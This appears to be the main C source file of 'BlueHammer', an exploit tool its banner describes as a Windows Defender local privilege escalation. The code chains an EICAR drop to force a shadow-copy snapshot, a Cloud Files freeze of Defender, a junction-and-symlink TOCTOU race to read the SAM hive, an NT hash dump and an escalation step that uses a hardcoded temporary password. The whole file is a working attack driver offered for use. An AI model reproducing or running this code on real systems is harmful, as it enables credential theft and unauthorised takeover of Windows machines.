#include "common.h"
#include "update.h"
#include "vss.h"
#include "cloudfiles.h"
#include "race.h"
#include "sam.h"
#include "escalate.h"
#include <objbase.h>

#pragma comment(lib, "ole32.lib")

// ---------------------------------------------------------------------------
// Configuration
// ---------------------------------------------------------------------------

static const WCHAR EICAR_DROP_PATH[]    = L"C:\\ProgramData\\eicar_test.com";
static const WCHAR SYNC_ROOT_PATH[]     = L"C:\\ProgramData\\BlueHammer_SyncRoot";
static const WCHAR TEMP_PASSWORD[]      = L"Blu3H@mm3r!Tmp99";
static const DWORD VSS_TIMEOUT_MS       = 60000;   // 60s for VSS creation
static const DWORD FREEZE_TIMEOUT_MS    = 30000;   // 30s for Defender freeze

// ---------------------------------------------------------------------------
// Usage
// ---------------------------------------------------------------------------

static void PrintBanner()
{
    printf("\n");
    printf("  ╔══════════════════════════════════════════════════╗\n");
    printf("  ║  BlueHammer — Windows Defender Signature LPE    ║\n");
    printf("  ║  TOCTOU Arbitrary File Read → SYSTEM            ║\n");
    printf("  ╚══════════════════════════════════════════════════╝\n");
    printf("\n");
}

static void PrintUsage(const WCHAR* wszExe)
{
    printf("Usage: %S [options]\n\n", wszExe);
    printf("Options:\n");
    printf("  --target <file>   Target file to read (default: SAM)\n");
    printf("  --dump-only       Only dump SAM hashes, don't escalate\n");
    printf("  --help            Show this help\n");
    printf("\n");
}

// ---------------------------------------------------------------------------
// Cleanup handler
// ---------------------------------------------------------------------------

typedef struct _CLEANUP_STATE {
    BOOL            bEicarDropped;
    WCHAR           wszEicarPath[MAX_PATH];
    PCF_FREEZE_CTX  pCfCtx;
    WCHAR           wszUpdateDir[MAX_PATH];
    BOOL            bCoInit;
} CLEANUP_STATE;

static void DoCleanup(CLEANUP_STATE* pState)
{
    LOG_INFO("=== Cleanup ===");

    if (pState->pCfCtx) {
        CloudFilesRelease(pState->pCfCtx);
        pState->pCfCtx = NULL;
    }

    if (pState->bEicarDropped) {
        CleanupEicar(pState->wszEicarPath);
        pState->bEicarDropped = FALSE;
    }

    // Remove sync root directory
    RemoveDirectoryW(SYNC_ROOT_PATH);

    // Clean up staged update directory
    if (pState->wszUpdateDir[0]) {
        // Delete files in the directory
        WCHAR wszSearch[MAX_PATH];
        wsprintfW(wszSearch, L"%s\\*", pState->wszUpdateDir);
        WIN32_FIND_DATAW fd;
        HANDLE hFind = FindFirstFileW(wszSearch, &fd);
        if (hFind != INVALID_HANDLE_VALUE) {
            do {
                if (!(fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)) {
                    WCHAR wszFile[MAX_PATH];
                    wsprintfW(wszFile, L"%s\\%s", pState->wszUpdateDir, fd.cFileName);
                    DeleteFileW(wszFile);
                }
            } while (FindNextFileW(hFind, &fd));
            FindClose(hFind);
        }
        RemoveDirectoryW(pState->wszUpdateDir);
    }

    if (pState->bCoInit) {
        CoUninitialize();
    }

    LOG_OK("Cleanup complete");
}

// ---------------------------------------------------------------------------
// Main
// ---------------------------------------------------------------------------

int main(int argc, char* argv[])
{
    CLEANUP_STATE cleanup = { 0 };
    BOOL bDumpOnly = FALSE;
    const WCHAR* wszTargetFile = SAM_REL_PATH;
    int exitCode = 1;

    PrintBanner();

    // Parse arguments (ASCII — sufficient for CLI flags)
    for (int i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--help") == 0 || strcmp(argv[i], "-h") == 0) {
            PrintUsage(L"BlueHammer.exe");
            return 0;
        }
        else if (strcmp(argv[i], "--dump-only") == 0) {
            bDumpOnly = TRUE;
        }
        else if (strcmp(argv[i], "--target") == 0 && i + 1 < argc) {
            // Convert narrow to wide
            static WCHAR wszTarget[MAX_PATH];
            MultiByteToWideChar(CP_ACP, 0, argv[++i], -1, wszTarget, MAX_PATH);
            wszTargetFile = wszTarget;
        }
    }

    // Initialize
    printf("[*] Initializing COM...\n"); fflush(stdout);
    CoInitializeEx(NULL, COINIT_MULTITHREADED);
    cleanup.bCoInit = TRUE;

    printf("[*] Resolving NT APIs...\n"); fflush(stdout);
    if (!InitNtApis()) {
        LOG_ERR("Failed to initialize NT APIs");
        DoCleanup(&cleanup);
        return 1;
    }

    // =====================================================================
    // Stage 1: Download Defender signature update
    // =====================================================================

    printf("[*] Stage 1: Download Defender Signature Update\n"); fflush(stdout);

    PBYTE pPayload = NULL;
    DWORD cbPayload = 0;

    if (!DownloadDefenderUpdate(&pPayload, &cbPayload)) {
        LOG_ERR("Stage 1 failed: could not download update");
        DoCleanup(&cleanup);
        return 1;
    }

    // Stage update files into temp directory
    if (!PrepareUpdateDirectory(pPayload, cbPayload, cleanup.wszUpdateDir)) {
        LOG_ERR("Stage 1 failed: could not prepare update directory");
        HeapFree(GetProcessHeap(), 0, pPayload);
        DoCleanup(&cleanup);
        return 1;
    }

    HeapFree(GetProcessHeap(), 0, pPayload);
    pPayload = NULL;

    // =====================================================================
    // Stage 2: Trigger VSS snapshot via EICAR
    // =====================================================================

    LOG_INFO("=== Stage 2: Trigger VSS Snapshot ===");

    wcscpy_s(cleanup.wszEicarPath, MAX_PATH, EICAR_DROP_PATH);

    if (!DropEicar(cleanup.wszEicarPath)) {
        LOG_ERR("Stage 2 failed: could not drop EICAR");
        DoCleanup(&cleanup);
        return 1;
    }
    cleanup.bEicarDropped = TRUE;

    WCHAR wszVSSDevice[MAX_PATH];
    if (!MonitorVSSCreation(wszVSSDevice, VSS_TIMEOUT_MS)) {
        LOG_ERR("Stage 2 failed: VSS snapshot not created within timeout");
        DoCleanup(&cleanup);
        return 1;
    }

    // =====================================================================
    // Stage 3: Freeze Defender via Cloud Files
    // =====================================================================

    LOG_INFO("=== Stage 3: Freeze Defender via Cloud Files ===");

    if (!CloudFilesFreeze(SYNC_ROOT_PATH, &cleanup.pCfCtx)) {
        LOG_ERR("Stage 3 failed: could not register sync root");
        DoCleanup(&cleanup);
        return 1;
    }

    if (!WaitForDefenderFreeze(cleanup.pCfCtx, FREEZE_TIMEOUT_MS)) {
        LOG_WARN("Defender freeze timed out — proceeding anyway (race may still succeed)");
    }

    // =====================================================================
    // Stage 4: TOCTOU Race — Junction + Symlink
    // =====================================================================

    LOG_INFO("=== Stage 4: TOCTOU Race ===");

    WCHAR wszLeakedFile[MAX_PATH];
    if (!ExecuteRace(cleanup.wszUpdateDir, wszVSSDevice, wszTargetFile, wszLeakedFile)) {
        LOG_ERR("Stage 4 failed: race did not succeed");
        DoCleanup(&cleanup);
        return 1;
    }

    // Release Defender freeze — no longer needed
    CloudFilesRelease(cleanup.pCfCtx);
    cleanup.pCfCtx = NULL;

    // =====================================================================
    // Stage 5: SAM Dump
    // =====================================================================

    LOG_INFO("=== Stage 5: SAM Hash Dump ===");

    SAM_DUMP_RESULT samResult;
    if (!DumpSAMHashes(wszLeakedFile, &samResult)) {
        LOG_ERR("Stage 5 failed: SAM dump unsuccessful");
        DoCleanup(&cleanup);
        return 1;
    }

    // Print summary
    LOG_INFO("--- Hash Dump Summary ---");
    for (DWORD i = 0; i < samResult.dwUserCount; i++) {
        SAM_USER_ENTRY* u = &samResult.Users[i];
        if (u->bHashValid) {
            printf("    RID %-6u %-24S ", u->dwRid, u->wszUsername);
            for (int j = 0; j < 16; j++) printf("%02X", u->bNTHash[j]);
            printf("\n");
        }
    }

    if (bDumpOnly) {
        LOG_OK("Dump-only mode — skipping escalation");
        exitCode = 0;
        DoCleanup(&cleanup);
        return exitCode;
    }

    // =====================================================================
    // Stage 6: Privilege Escalation
    // =====================================================================

    LOG_INFO("=== Stage 6: Privilege Escalation ===");

    if (EscalateAll(&samResult, TEMP_PASSWORD)) {
        exitCode = 0;
    } else {
        LOG_ERR("Escalation failed — no admin accounts available");
    }

    // =====================================================================
    // Cleanup
    // =====================================================================

    DoCleanup(&cleanup);
    return exitCode;
}
